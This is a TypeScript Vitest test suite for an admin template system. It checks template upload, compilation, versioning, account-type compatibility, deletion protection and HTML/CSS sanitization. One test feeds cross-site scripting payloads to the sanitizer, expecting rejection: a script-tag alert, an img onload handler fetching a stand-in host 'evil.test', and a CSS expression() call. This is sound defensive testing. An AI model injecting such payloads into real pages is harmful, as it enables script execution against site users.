import { describe, it, expect, beforeAll } from 'vitest';
import { PGlite } from '@electric-sql/pglite';
import { drizzle } from 'drizzle-orm/pglite';
import { eq, sql } from 'drizzle-orm';
import fs from 'fs';
import path from 'path';
import { BadRequestException, ConflictException, ForbiddenException, NotFoundException } from '@nestjs/common';
import * as schema from '../database/schema';
import { AdminService } from '../modules/admin/admin.service';
import { ActivityLogService } from '../modules/admin/activity-log.service';
import { TemplatesService } from '../modules/templates/templates.service';
import { ProfilesService } from '../modules/profiles/profiles.service';
import { compileProfileTemplate, renderTemplateWithData } from '../modules/templates/template-compiler';
import type { ActorContext } from '../common/types';

describe('Admin Template Management System — Upload, Compile, Versioning, Compatibility & Security', () => {
  let db: any;
  let adminService: AdminService;
  let templatesService: TemplatesService;
  let profilesService: ProfilesService;

  const adminActor: ActorContext = { userId: 'adm_tpl_1', orgId: null, role: 'super_admin', isAdmin: true };
  const personalActor: ActorContext = { userId: 'usr_pers_tpl', orgId: null, role: 'user', isAdmin: false };
  const businessActor: ActorContext = { userId: 'usr_biz_tpl', orgId: null, role: 'user', isAdmin: false };

  beforeAll(async () => {
    const pglite = new PGlite();
    db = drizzle(pglite, { schema });

    const migrationsDir = path.resolve(__dirname, '../database/migrations');
    const files = fs.readdirSync(migrationsDir).filter((f) => f.endsWith('.sql')).sort();
    for (const file of files) {
      const migrationSql = fs.readFileSync(path.join(migrationsDir, file), 'utf-8');
      await pglite.exec(migrationSql);
    }

    const dbService = {
      db,
      withActor: async (actor: ActorContext, fn: (tx: any) => Promise<any>) => {
        return db.transaction(async (tx: any) => {
          await tx.execute(sql`SELECT set_config('app.current_user_id', ${actor.userId}, true)`);
          await tx.execute(sql`SELECT set_config('app.is_admin', ${actor.isAdmin ? 'true' : 'false'}, true)`);
          return fn(tx);
        });
      },
    } as any;

    const redisStub = {
      get: async () => null,
      set: async () => undefined,
      del: async () => undefined,
    } as any;

    const activityLog = new ActivityLogService(dbService);
    adminService = new AdminService(dbService, redisStub, activityLog);
    templatesService = new TemplatesService(dbService);
    profilesService = new ProfilesService(dbService, redisStub);

    await db.insert(schema.users).values([
      { id: 'adm_tpl_1', name: 'Template Admin', email: 'tpladm@taptch.test', systemRole: 'super_admin', status: 'active' },
      { id: 'usr_pers_tpl', name: 'Personal User', email: 'pers@taptch.test', accountType: 'personal', systemRole: 'user', status: 'active' },
      { id: 'usr_biz_tpl', name: 'Business User', email: 'biz@taptch.test', accountType: 'business', business: 'Essar Corp', systemRole: 'user', status: 'active' },
    ]);
  });

  const sampleHtml = `
    <div class="exec-card">
      <h1>{{displayName}}</h1>
      {{#if headline}}<p class="role">{{headline}}</p>{{/if}}
      {{#if bio}}<p class="bio">{{bio}}</p>{{/if}}
      {{#each ventures}}<div class="venture">{{companyName}} - {{roleTitle}}</div>{{/each}}
      {{#each products}}<div class="prod">{{title}} ({{price}})</div>{{/each}}
    </div>
  `;
  const sampleCss = `
    body { background: #101014; }
    .exec-card { padding: 24px; border-radius: 16px; color: #fff; }
  `;

  it('Test A & B: creates draft template, preserves HTML+CSS, detects bindings, and renders dynamic data safely', async () => {
    const created = await adminService.createTemplate(
      {
        name: 'Executive Gold HTML',
        description: 'Custom uploaded HTML+CSS template',
        category: 'luxury',
        templateType: 'BOTH',
        htmlContent: sampleHtml,
        cssContent: sampleCss,
        publishImmediately: false,
      },
      adminActor,
    );

    expect(created.status).toBe('DRAFT');
    expect(created.isActive).toBe(false);
    expect(created.currentVersion).toBe(1);
    expect(created.publishedVersion).toBeNull();
    expect(created.compiledPackage.scopedCss).toContain('.taptch-tpl-root');
    expect(created.compiledPackage.scopedCss).toContain('.exec-card');
    expect(created.compiledPackage.detectedBindings).toContain('displayName');

    // Unpublished draft cannot be accessed publicly
    await expect(templatesService.findOne(created.id)).rejects.toThrow(NotFoundException);

    // Dynamic rendering with ventures, products, and missing optional bio
    const rendered = renderTemplateWithData(created.compiledPackage.sanitizedHtml, {
      displayName: 'Essar <Corp>',
      headline: 'Industrial Group',
      bio: '',
      ventures: [
        { companyName: 'Essar Steel', roleTitle: 'HQ' },
        { companyName: 'Essar Energy', roleTitle: 'Division' },
      ],
      products: [{ title: 'Titanium Card', price: '2999' }],
    });

    expect(rendered).toContain('Essar &lt;Corp&gt;');
    expect(rendered).not.toContain('class="bio"');
    expect(rendered).toContain('Essar Steel - HQ');
    expect(rendered).toContain('Essar Energy - Division');
    expect(rendered).toContain('Titanium Card (2999)');
  });

  it('Test C & D: publishes, preserves published version during draft edit, enforces compatibility, disables safely, duplicates, and protects deletion', async () => {
    const bizOnly = await adminService.createTemplate(
      {
        name: 'Corporate Suite HTML',
        category: 'corporate',
        templateType: 'BUSINESS',
        htmlContent: '<div class="corp"><h1>{{businessName}}</h1></div>',
        cssContent: '.corp { background: #000; color: #fff; }',
        publishImmediately: true,
      },
      adminActor,
    );

    expect(bizOnly.status).toBe('PUBLISHED');
    expect(bizOnly.isActive).toBe(true);
    expect(bizOnly.publishedVersion).toBe(1);

    // Edit creates v2 DRAFT while preserving published v1 compiledPackage
    const edited = await adminService.updateTemplate(
      bizOnly.id,
      {
        htmlContent: '<div class="corp-v2"><h1>{{businessName}}</h1></div>',
        changeNotes: 'v2 layout',
      },
      adminActor,
    );
    expect(edited.currentVersion).toBe(2);
    expect(edited.publishedVersion).toBe(1);
    expect(edited.compiledPackage.sanitizedHtml).toContain('class="corp"');

    // Publish v2 promotes v2
    const publishedV2 = await adminService.publishTemplate(bizOnly.id, 2, adminActor);
    expect(publishedV2.publishedVersion).toBe(2);
    expect(publishedV2.compiledPackage.sanitizedHtml).toContain('class="corp-v2"');

    // Compatibility filtering in TemplatesService
    const personalList = await templatesService.findAll({ accountType: 'personal' });
    const businessList = await templatesService.findAll({ accountType: 'business' });
    expect(personalList.some((t) => t.id === bizOnly.id)).toBe(false);
    expect(businessList.some((t) => t.id === bizOnly.id)).toBe(true);

    // Personal account cannot create profile with Business-only template
    await expect(
      profilesService.create(personalActor, {
        displayName: 'Personal Attempt',
        slug: 'pers-attempt-tpl',
        profileType: 'personal',
        templateId: bizOnly.id,
      }),
    ).rejects.toThrow(ForbiddenException);

    // Business account creates and publishes profile with Business template
    const bizProfile = await profilesService.create(businessActor, {
      displayName: 'Essar Official',
      slug: 'essar-official-tpl',
      profileType: 'business',
      templateId: bizOnly.id,
    });
    await db
      .update(schema.profiles)
      .set({ status: 'PUBLISHED', publishedAt: new Date() })
      .where(eq(schema.profiles.id, bizProfile.id));

    // Disabling template removes it from Studio list, but existing public profile still renders it!
    await adminService.updateTemplate(bizOnly.id, { isActive: false }, adminActor);
    const bizListAfterDisable = await templatesService.findAll({ accountType: 'business' });
    expect(bizListAfterDisable.some((t) => t.id === bizOnly.id)).toBe(false);

    const publicSnap = await profilesService.findBySlug('essar-official-tpl');
    expect((publicSnap as any).customTemplate?.id).toBe(bizOnly.id);
    expect((publicSnap as any).customTemplate?.compiledPackage?.sanitizedHtml).toContain('corp-v2');

    // Deletion blocked while active profile uses it
    await expect(adminService.deleteTemplate(bizOnly.id, adminActor)).rejects.toThrow(ConflictException);

    // Duplicate creates independent DRAFT copy that CAN be deleted
    const dup = await adminService.duplicateTemplate(bizOnly.id, adminActor);
    expect(dup.id).not.toBe(bizOnly.id);
    expect(dup.status).toBe('DRAFT');
    const delRes = await adminService.deleteTemplate(dup.id, adminActor);
    expect(delRes.deleted).toBe(true);
  });

  it('Test E: rejects script injection, inline event handlers, and unsafe CSS expressions', async () => {
    await expect(
      adminService.createTemplate(
        {
          name: 'Malicious Script Template',
          category: 'luxury',
          templateType: 'PERSONAL',
          htmlContent: '<div>{{displayName}}<script>alert(1)</script></div>',
          cssContent: '.x { color: red; }',
        },
        adminActor,
      ),
    ).rejects.toThrow(BadRequestException);

    await expect(
      adminService.createTemplate(
        {
          name: 'Malicious Onload Template',
          category: 'luxury',
          templateType: 'PERSONAL',
          htmlContent: '<img src="https://example.com/a.png" onload="fetch(\'https://evil.test\')" />',
          cssContent: '',
        },
        adminActor,
      ),
    ).rejects.toThrow(BadRequestException);

    const preview = compileProfileTemplate({
      html: '<div>{{displayName}}<script>alert(1)</script></div>',
      css: '.a { width: expression(alert(1)); }',
      strictRejectScripts: false,
    });
    expect(preview.warnings.length).toBeGreaterThan(0);
    expect(preview.compiledPackage.sanitizedHtml).not.toContain('<script');
  });

  it('preserves HTML, CSS, compiledPackage, and version when performing metadata-only updates', async () => {
    const created = await adminService.createTemplate(
      {
        name: 'Metadata Preservation Template',
        description: 'Initial desc',
        category: 'luxury',
        templateType: 'PERSONAL',
        htmlContent: '<div class="orig"><h1>{{displayName}}</h1></div>',
        cssContent: '.orig { color: gold; }',
        publishImmediately: true,
      },
      adminActor,
    );

    const updated = await adminService.updateTemplate(
      created.id,
      {
        name: 'Updated Metadata Name',
        description: 'Updated desc only',
        category: 'corporate',
        templateType: 'BOTH',
        tags: ['gold', 'executive'],
      },
      adminActor,
    );

    expect(updated.name).toBe('Updated Metadata Name');
    expect(updated.description).toBe('Updated desc only');
    expect(updated.category).toBe('corporate');
    expect(updated.templateType).toBe('BOTH');
    expect(updated.htmlContent).toBe('<div class="orig"><h1>{{displayName}}</h1></div>');
    expect(updated.cssContent).toBe('.orig { color: gold; }');
    expect(updated.currentVersion).toBe(1);
    expect(updated.publishedVersion).toBe(1);
    expect((updated.compiledPackage as any).sanitizedHtml).toContain('class="orig"');
  });
});
